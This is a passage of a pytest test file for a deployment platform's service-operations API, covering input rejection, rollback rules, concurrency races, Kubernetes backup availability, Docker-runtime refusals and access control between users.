        f"/services/{database_id}",
        headers={"Authorization": f"Bearer {seed['token']}"},
        json={"build_config": {"managed_image": "postgres:16-alpine", "data_role": "primary"}},
    )
    assert changed_app.status_code == 200, changed_app.text
    assert changed_database.status_code == 200, changed_database.text

    job = client.post(
        f"/services/{app_id}/operations/jobs/run",
        headers=headers(seed, "untrusted-job-command"),
        json={"command": ["echo", "would-be-rce"]},
    )
    replica = client.post(
        f"/services/{database_id}/operations/data/read-replicas",
        headers=headers(seed, "untrusted-data-engine"),
        json={"replicas": 1},
    )
    storage = client.post(
        f"/services/{database_id}/operations/data/storage",
        headers=headers(seed, "untrusted-data-storage"),
        json={"current_size_mb": 1024, "requested_size_mb": 2048},
    )

    assert job.status_code == 422, job.text
    assert replica.status_code == 422, replica.text
    assert storage.status_code == 422, storage.text


@pytest.mark.parametrize(
    ("image", "expected_status"),
    (
        ("postgres:16-alpine", 422),
        ("redis:7-alpine", 422),
        ("mongo:7", 422),
        ("custom:latest", 422),
    ),
)
def test_sql_data_operations_use_persisted_engine_metadata(
    client: TestClient, seed: dict[str, str], engine: Engine, image: str, expected_status: int
) -> None:
    with Session(engine) as session:
        environment_id = session.get(Service, UUID(seed["app"])).environment_id
        engine_name = image.split(":", 1)[0]
        data_service = Service(
            environment_id=environment_id,
            name=f"engine-{engine_name}",
            kind=ServiceKind.DATABASE,
            build_config={"managed_image": "untrusted-browser-value"},
        )
        session.add(data_service)
        session.flush()
        session.add(
            ServiceManagedCapabilities(
                service_id=data_service.id,
                database_engine=engine_name,
                data_role="primary",
                source="test",
            )
        )
        session.commit()
        add_to_import(session, data_service)
        service_id = str(data_service.id)
    response = client.post(
        f"/services/{service_id}/operations/data/read-replicas",
        headers=headers(seed, f"engine-{image}"),
        json={"replicas": 1},
    )
    assert response.status_code == expected_status, response.text


def test_rollback_rejects_database_services_even_with_a_valid_artifact(
    client: TestClient, seed: dict[str, str], engine: Engine
) -> None:
    primary_id = UUID(seed["primary"])
    with Session(engine) as session:
        deployment = Deployment(
            service_id=primary_id,
            status=DeploymentStatus.SUPERSEDED,
            image_tag="registry.local/postgres:immutable",
        )
        session.add(deployment)
        session.commit()
        deployment_id = str(deployment.id)
    response = client.post(
        f"/services/{primary_id}/operations/rollback",
        headers=headers(seed, "database-rollback"),
        json={"deployment_id": deployment_id},
    )
    assert response.status_code == 422, response.text


def test_concurrent_distinct_operations_retain_both_desired_fields_and_audits(
    tmp_path: Path,
) -> None:
    engine = create_engine(
        f"sqlite:///{tmp_path / 'concurrent-operations.db'}",
        connect_args={"check_same_thread": False, "timeout": 15},
    )
    SQLModel.metadata.create_all(engine)
    try:
        with Session(engine) as session:
            owner = User(email="concurrent-owner@example.com", password_hash="x")
            session.add(owner)
            session.commit()
            project = Project(name="concurrent", owner_id=owner.id)
            session.add(project)
            session.commit()
            environment = Environment(project_id=project.id, name="production")
            session.add(environment)
            session.commit()
            service = Service(environment_id=environment.id, name="api", kind=ServiceKind.APP)
            session.add(service)
            session.commit()
            service_id, owner_id = service.id, owner.id

        barrier = Barrier(2)

        def submit(kind: OperationKind, requested: dict[str, Any], key: str) -> str:
            with Session(engine) as session:
                barrier.wait(timeout=10)
                return str(
                    operation_ops.create_operation(
                        session,
                        service_id=service_id,
                        kind=kind,
                        requested=requested,
                        idempotency_key=key,
                        owner_id=owner_id,
                    ).id
                )

        with ThreadPoolExecutor(max_workers=2) as executor:
            results = list(
                executor.map(
                    lambda args: submit(*args),
                    (
                        (OperationKind.SCALE, {"replicas": 2}, "concurrent-scale"),
                        (
                            OperationKind.RESOURCES,
                            {"cpu_request": "250m", "memory_limit_mb": 512},
                            "concurrent-resources",
                        ),
                    ),
                )
            )
        assert len(set(results)) == 2
        with Session(engine) as session:
            state = operation_ops.get_operations_state(session, service_id, owner_id=owner_id)
            history = operation_ops.list_operations(session, service_id, owner_id=owner_id)
        assert state.desired["replicas"] == 2
        assert state.desired["resources"]["cpu_request"] == "250m"
        assert {operation.kind for operation in history} == {
            OperationKind.SCALE,
            OperationKind.RESOURCES,
        }
    finally:
        engine.dispose()


def test_concurrent_schedule_cancel_and_resource_update_preserve_both_intents(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Cancelling a schedule must not overwrite a simultaneous desired-state write."""
    engine = create_engine(
        f"sqlite:///{tmp_path / 'schedule-cancel-race.db'}",
        connect_args={"check_same_thread": False, "timeout": 15},
    )
    SQLModel.metadata.create_all(engine)
    try:
        with Session(engine) as session:
            owner = User(email="schedule-owner@example.com", password_hash="x")
            session.add(owner)
            session.commit()
            project = Project(name="schedules", owner_id=owner.id)
            session.add(project)
            session.commit()
            environment = Environment(project_id=project.id, name="production")
            session.add(environment)
            session.commit()
            service = Service(environment_id=environment.id, name="worker", kind=ServiceKind.APP)
            session.add(service)
            session.commit()
            session.add(
                ServiceManagedCapabilities(
                    service_id=service.id,
                    allowed_job_commands=[["python", "cleanup.py"]],
                    source="test",
                )
            )
            session.commit()
            schedule = operation_ops.create_operation(
                session,
                service_id=service.id,
                kind=OperationKind.SCHEDULE,
                requested={
                    "command": ["python", "cleanup.py"],
                    "cron": "0 * * * *",
                    "timeout_seconds": 900,
                    "retries": 1,
                    "concurrency_policy": "forbid",
                },
                idempotency_key="scheduled-cleanup",
                owner_id=owner.id,
            )
            service_id, owner_id, schedule_id = service.id, owner.id, schedule.id

        stale_state_loaded = Event()
        allow_cancel = Event()
        original_state_for = operation_ops._state_for

        def delayed_state_for(session: Session, service: Service):
            state = original_state_for(session, service)
            if session.info.get("schedule_cancel"):
                stale_state_loaded.set()
                assert allow_cancel.wait(timeout=10)
            return state

        monkeypatch.setattr(operation_ops, "_state_for", delayed_state_for)

        def cancel() -> None:
            with Session(engine) as session:
                session.info["schedule_cancel"] = True
                operation_ops.delete_schedule(
                    session,
                    service_id=service_id,
                    operation_id=schedule_id,
                    owner_id=owner_id,
                )

        def configure_resources() -> None:
            assert stale_state_loaded.wait(timeout=10)
            with Session(engine) as session:
                operation_ops.create_operation(
                    session,
                    service_id=service_id,
                    kind=OperationKind.RESOURCES,
                    requested={"cpu_request": "250m", "memory_limit_mb": 512},
                    idempotency_key="concurrent-resources-after-cancel",
                    owner_id=owner_id,
                )
            allow_cancel.set()

        with ThreadPoolExecutor(max_workers=2) as executor:
            cancelling = executor.submit(cancel)
            updating = executor.submit(configure_resources)
            cancelling.result(timeout=15)
            updating.result(timeout=15)

        with Session(engine) as session:
            state = operation_ops.get_operations_state(session, service_id, owner_id=owner_id)
            history = operation_ops.list_operations(session, service_id, owner_id=owner_id)
        assert state.desired["resources"]["cpu_request"] == "250m"
        assert state.desired["schedules"] == []
        cancelled = next(item for item in history if item.id == schedule_id)
        assert cancelled.status is operation_ops.OperationStatus.CANCELLED
    finally:
        engine.dispose()


def test_concurrent_initial_state_reads_create_one_row_without_errors(tmp_path: Path) -> None:
    engine = create_engine(
        f"sqlite:///{tmp_path / 'initial-state-race.db'}",
        connect_args={"check_same_thread": False, "timeout": 15},
    )
    SQLModel.metadata.create_all(engine)
    try:
        with Session(engine) as session:
            owner = User(email="initial-owner@example.com", password_hash="x")
            session.add(owner)
            session.commit()
            project = Project(name="initial", owner_id=owner.id)
            session.add(project)
            session.commit()
            environment = Environment(project_id=project.id, name="production")
            session.add(environment)
            session.commit()
            service = Service(environment_id=environment.id, name="api", kind=ServiceKind.APP)
            session.add(service)
            session.commit()
            service_id, owner_id = service.id, owner.id

        barrier = Barrier(2)

        def read_state() -> int:
            with Session(engine) as session:
                barrier.wait(timeout=10)
                return operation_ops.get_operations_state(
                    session, service_id, owner_id=owner_id
                ).version

        with ThreadPoolExecutor(max_workers=2) as executor:
            assert list(executor.map(lambda _: read_state(), range(2))) == [0, 0]
        with Session(engine) as session:
            count = session.exec(
                sa.select(sa.func.count()).select_from(operation_ops.ServiceOperationsState)
            ).one()[0]
        assert count == 1
    finally:
        engine.dispose()


def _catalog_postgres_with_backups(
    engine: Engine, monkeypatch: pytest.MonkeyPatch, seed: dict[str, str]
) -> None:
    with Session(engine) as session:
        capability = session.exec(
            sa.select(ServiceManagedCapabilities).where(
                ServiceManagedCapabilities.service_id == UUID(seed["primary"])
            )
        ).scalar_one()
        capability.source = "catalog"
        session.add(capability)
        session.commit()
    monkeypatch.setenv("RUDDER_KUBERNETES_POSTGRES_OPERATOR", "cloudnativepg")
    monkeypatch.setenv("RUDDER_KUBERNETES_BACKUP_S3_ENDPOINT", "http://minio:9000")
    monkeypatch.setenv("RUDDER_KUBERNETES_BACKUP_S3_BUCKET", "rudder-backups")
    monkeypatch.setenv("RUDDER_KUBERNETES_BACKUP_S3_ACCESS_KEY", "minio")
    monkeypatch.setenv("RUDDER_KUBERNETES_BACKUP_S3_SECRET_KEY", "test-secret")
    get_settings.cache_clear()


def _remove_from_import(engine: Engine, service_id: str) -> None:
    with Session(engine) as session:
        session.execute(
            sa.delete(GitHubImportService).where(
                GitHubImportService.service_id == UUID(service_id)
            )
        )
        session.commit()


def test_backup_is_advertised_and_accepted_for_a_standalone_catalog_postgres(
    client: TestClient, engine: Engine, seed: dict[str, str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """A directly created catalog Postgres is released on Kubernetes too.

    Its own one-member release renders the CloudNativePG Cluster and applies
    backup, read-replica and storage intent, so the controls are offered and
    accepted exactly as for a member of an imported graph.
    """
    _catalog_postgres_with_backups(engine, monkeypatch, seed)
    _remove_from_import(engine, seed["primary"])

    envelope = client.get(
        f"/services/{seed['primary']}/operations?format=envelope", headers=headers(seed)
    )
    assert envelope.status_code == 200, envelope.text
    capabilities = envelope.json()["capabilities"]
    for flag in (
        "operations_available",
        "backup_available",
        "read_replicas_available",
        "storage_expansion_available",
    ):
        assert capabilities[flag] is True, flag
    assert "operations" not in capabilities["unavailable_reasons"]

    response = client.post(
        f"/services/{seed['primary']}/operations/data/backups",
        headers=headers(seed, "standalone-backup"),
        json={"retention_days": 7},
    )
    assert response.status_code == 202, response.text


def test_operations_are_refused_for_a_standalone_service_kubernetes_cannot_release(
    client: TestClient, engine: Engine, seed: dict[str, str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """The one genuinely unsupported standalone case keeps a clear 422.

    A standalone service whose Kubernetes name collides with a member of an
    imported graph in the same environment namespace is never released, so
    its operations would never reconcile.
    """
    with Session(engine) as session:
        app = session.get(Service, UUID(seed["app"]))
        assert app is not None
        child = Service(environment_id=app.environment_id, name="queue-worker")
        clashing = Service(environment_id=app.environment_id, name="worker")
        session.add_all((child, clashing))
        session.commit()
        imported = session.exec(sa.select(GitHubImport)).scalars().one()
        session.add(
            GitHubImportService(
                github_import_id=imported.id,
                service_id=child.id,
                compose_service="worker",
                role="worker",
            )
        )
        session.commit()
        clashing_id = str(clashing.id)

    envelope = client.get(
        f"/services/{clashing_id}/operations?format=envelope", headers=headers(seed)
    )
    capabilities = envelope.json()["capabilities"]
    assert capabilities["operations_available"] is False
    assert "Kubernetes name 'worker'" in capabilities["unavailable_reasons"]["operations"]
    response = client.post(
        f"/services/{clashing_id}/operations/scale",
        headers=headers(seed, "clash-scale"),
        json={"replicas": 2},
    )
    assert response.status_code == 422, response.text
    assert "Kubernetes name 'worker'" in response.json()["message"]
    assert response.json()["details"]["runtime"] == "kubernetes"


def test_docker_runtime_refuses_every_operation_except_release_restore(
    client: TestClient, engine: Engine, seed: dict[str, str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """Docker never applies operation intent; accepting it left rows pending forever."""
    monkeypatch.setenv("RUDDER_RUNTIME", "docker")
    get_settings.cache_clear()

    envelope = client.get(
        f"/services/{seed['app']}/operations?format=envelope", headers=headers(seed)
    )
    capabilities = envelope.json()["capabilities"]
    assert capabilities["operations_available"] is False
    assert capabilities["job_commands_available"] is False
    assert capabilities["rollback_available"] is True
    assert "Docker runtime" in capabilities["unavailable_reasons"]["operations"]
    assert "Docker runtime" in capabilities["unavailable_reasons"]["jobs"]

    for path, body in (
        ("/operations/scale", {"replicas": 2}),
        ("/operations/resources", {"cpu_limit": "1"}),
        ("/operations/autoscaling", {"min_replicas": 1, "max_replicas": 3}),
        ("/operations/placement", {"topology_spread": True}),
        ("/operations/rollout", {"strategy": "rolling"}),
        ("/operations/observability", {"prometheus": True}),
        ("/operations/jobs/run", {"command": ["python", "cleanup.py"]}),
        ("/operations/schedules", {"cron": "0 * * * *", "command": ["python", "cleanup.py"]}),
    ):
        response = client.post(
            f"/services/{seed['app']}{path}", headers=headers(seed, path), json=body
        )
        assert response.status_code == 422, (path, response.text)
        assert "Docker runtime" in response.json()["message"], path

    backup = client.post(
        f"/services/{seed['primary']}/operations/data/backups",
        headers=headers(seed, "docker-backup"),
        json={"retention_days": 7},
    )
    assert backup.status_code == 422, backup.text
    assert "Docker runtime" in backup.json()["message"]


def test_rollback_on_kubernetes_is_accepted_for_a_standalone_service(
    client: TestClient, engine: Engine, seed: dict[str, str]
) -> None:
    """A standalone service's restore moves its own stable route and private name."""
    with Session(engine) as session:
        deployment = Deployment(
            service_id=UUID(seed["app"]),
            status=DeploymentStatus.SUPERSEDED,
            image_tag="registry.local/api:immutable",
        )
        session.add(deployment)
        session.commit()
        deployment_id = str(deployment.id)
    _remove_from_import(engine, seed["app"])
    with Session(engine) as session:
        session.execute(sa.delete(GitHubImport))
        session.commit()

    response = client.post(
        f"/services/{seed['app']}/operations/rollback",
        headers=headers(seed, "rollback-standalone"),
        json={"deployment_id": deployment_id},
    )
    assert response.status_code == 202, response.text


def test_refusals_still_hide_other_users_services(
    client: TestClient, seed: dict[str, str], monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("RUDDER_RUNTIME", "docker")
    get_settings.cache_clear()
    response = client.post(
        f"/services/{seed['app']}/operations/scale",
        headers={"Authorization": f"Bearer {seed['intruder_token']}", "Idempotency-Key": "x"},
        json={"replicas": 2},
    )
    assert response.status_code == 404, response.text
